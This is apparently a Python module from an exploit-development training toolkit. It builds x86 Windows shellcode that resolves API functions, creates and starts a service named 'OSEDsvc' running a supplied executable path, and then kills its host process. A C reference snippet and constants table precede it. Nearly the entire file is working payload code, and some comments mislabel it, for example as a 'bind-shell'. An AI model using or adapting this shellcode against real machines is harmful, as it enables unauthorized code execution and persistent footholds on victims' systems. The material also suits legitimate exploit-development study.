"""
SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
SC_HANDLE svc = CreateServiceA(
    scm,
    "OSEDsvc",
    "OSEDsvc",
    SERVICE_ALL_ACCESS,
    SERVICE_WIN32_OWN_PROCESS,
    SERVICE_AUTO_START,
    SERVICE_ERROR_NORMAL,
    "C:\\Windows\\Temp\\svc.exe",
    NULL, NULL, NULL, NULL, NULL
);
StartServiceA(svc, 0, NULL);
CloseServiceHandle(svc);
CloseServiceHandle(scm);

Key constants:
Constant	Value
SERVICE_ALL_ACCESS	0x000F01FF
SERVICE_WIN32_OWN_PROCESS	0x10
SERVICE_AUTO_START	0x2
SERVICE_DEMAND_START	0x3
SERVICE_ERROR_NORMAL	0x1
"""

"""Bring-your-own-shellcode example for ``shellcoder-v2.py --custom``.

This wrapper demonstrates the custom-module contract while reusing the
educational bind-shell builder as a starting point for further changes.
"""

from shellcode.payload_utils import (
  flatten_asm,
  format_shellcode_asm,
)
from shellcode.push_string import push_string
from shellcode.shellcode_helper import ShellcodeHelper

def svc_shellcode(cmd, bad_bytes=None):
  """Return bind-shell assembly using the standard custom-module signature.

  """
  var = ShellcodeHelper(bad_bytes=bad_bytes)

  # Add functions
  f_term_process = "TerminateProcess" # kernel32.dll
  f_open_sc_manager_a = "OpenSCManagerA" # advapi32.dll
  f_create_service_a = "CreateServiceA" # advapi32.dll
  f_start_service_a = "StartServiceA" # advapi32.dll

  for function_name in (
        f_term_process,
        f_open_sc_manager_a,
        f_create_service_a,
        f_start_service_a
    ):
        var.add(function_name)

  # Add variables as needed
  v_command = "command"
  v_sc_hande = "sc_hande"
  v_name = "service_name"
  v_svc_handle = "svc_handle"

  var.add(v_command)
  var.add(v_sc_hande)
  var.add(v_name)
  var.add(v_svc_handle)

  asm = [
    "start:",
    var.get_esp_setup()                    , # reserve scratch space for variables and temporary structures
    var.get_clear_variables()              , # zero the stack-backed variable area
    var.get_common_shellcode()             , # locate kernel32 and bootstrap resolver helpers

    # Directly after the common shellcode, the find function routine will look in kernel32.dll until the
    # next library is loaded
    "   resolve_symbols_kernel32:         ",
    var.find_function(f_term_process)      ,
    "   load_advapi:                      ",  # load advapi
    var.load_library("advapi32.dll"),
    "   resolve_symbols_advapi:         ",
    var.find_function(f_open_sc_manager_a),
    var.find_function(f_create_service_a),
    var.find_function(f_start_service_a),
    "   call_open_sc_manager_a:         ",
    # SC_MANAGER_ALL_ACCESS (0x000F003F)
    "   mov eax, 0xfff0ffc1             ",
    "   neg eax                         ",
    "   push eax                        ",
    "   xor eax, eax                    ",
    "   push eax                        ",
    "   push eax                        ",
    var.call_function(f_open_sc_manager_a),
    var.write_var(v_sc_hande),              # save OpenSCManagerA result ,,, handle
    "   create_service_path:            ",
    push_string(cmd, target_reg="esi"),
    var.write_var(v_command, reg_src="esi"),
    "   create_name:                    ",
    push_string("OSEDsvc", target_reg="esi"),
    var.write_var(v_name, reg_src="esi"),
    "   call_create_service_a:           ",
    "   xor eax, eax                     ",
    "   push eax                         ",
    "   push eax                         ",
    "   push eax                         ",
    "   push eax                         ",
    "   push eax                         ",
    var.push_var_value(v_command, "esi"),
    "   inc eax                          ",             # SERVICE_ERROR_NORMAL
    "   push eax                         ",
    "   inc eax                          ",
    "   inc eax                          ",             # SERVICE_DEMAND_START=0x00000003
    "   push eax                         ",
    # SERVICE_WIN32_OWN_PROCESS = 0x00000010
    "   mov al, 0x10                     ",
    "   push eax                         ",
    # SERVICE_ALL_ACCESS (0x000F01FF)
    "   mov eax, 0xfff0fe01             ",
    "   neg eax                         ",
    "   push eax                        ",
    var.push_var_value(v_name, "esi"),
    var.push_var_value(v_name, "esi"),
    var.push_var_value(v_sc_hande),
    var.call_function(f_create_service_a),
    var.write_var(v_svc_handle),
    "   call_start_svca:                 ",
    "   xor eax, eax                     ",
    "   push eax                         ",
    "   push eax                         ",
    var.push_var_value(v_svc_handle),
    var.call_function(f_start_service_a),
    "   exec_shellcode:                   ",  # terminate the original thread/process context after the child is created
        "       xor ecx, ecx             ;",
        "       push ecx                 ;",
        "       push 0xffffffff          ;",
        var.call_function(f_term_process),
  ]
  return format_shellcode_asm("\n".join(flatten_asm(asm)))
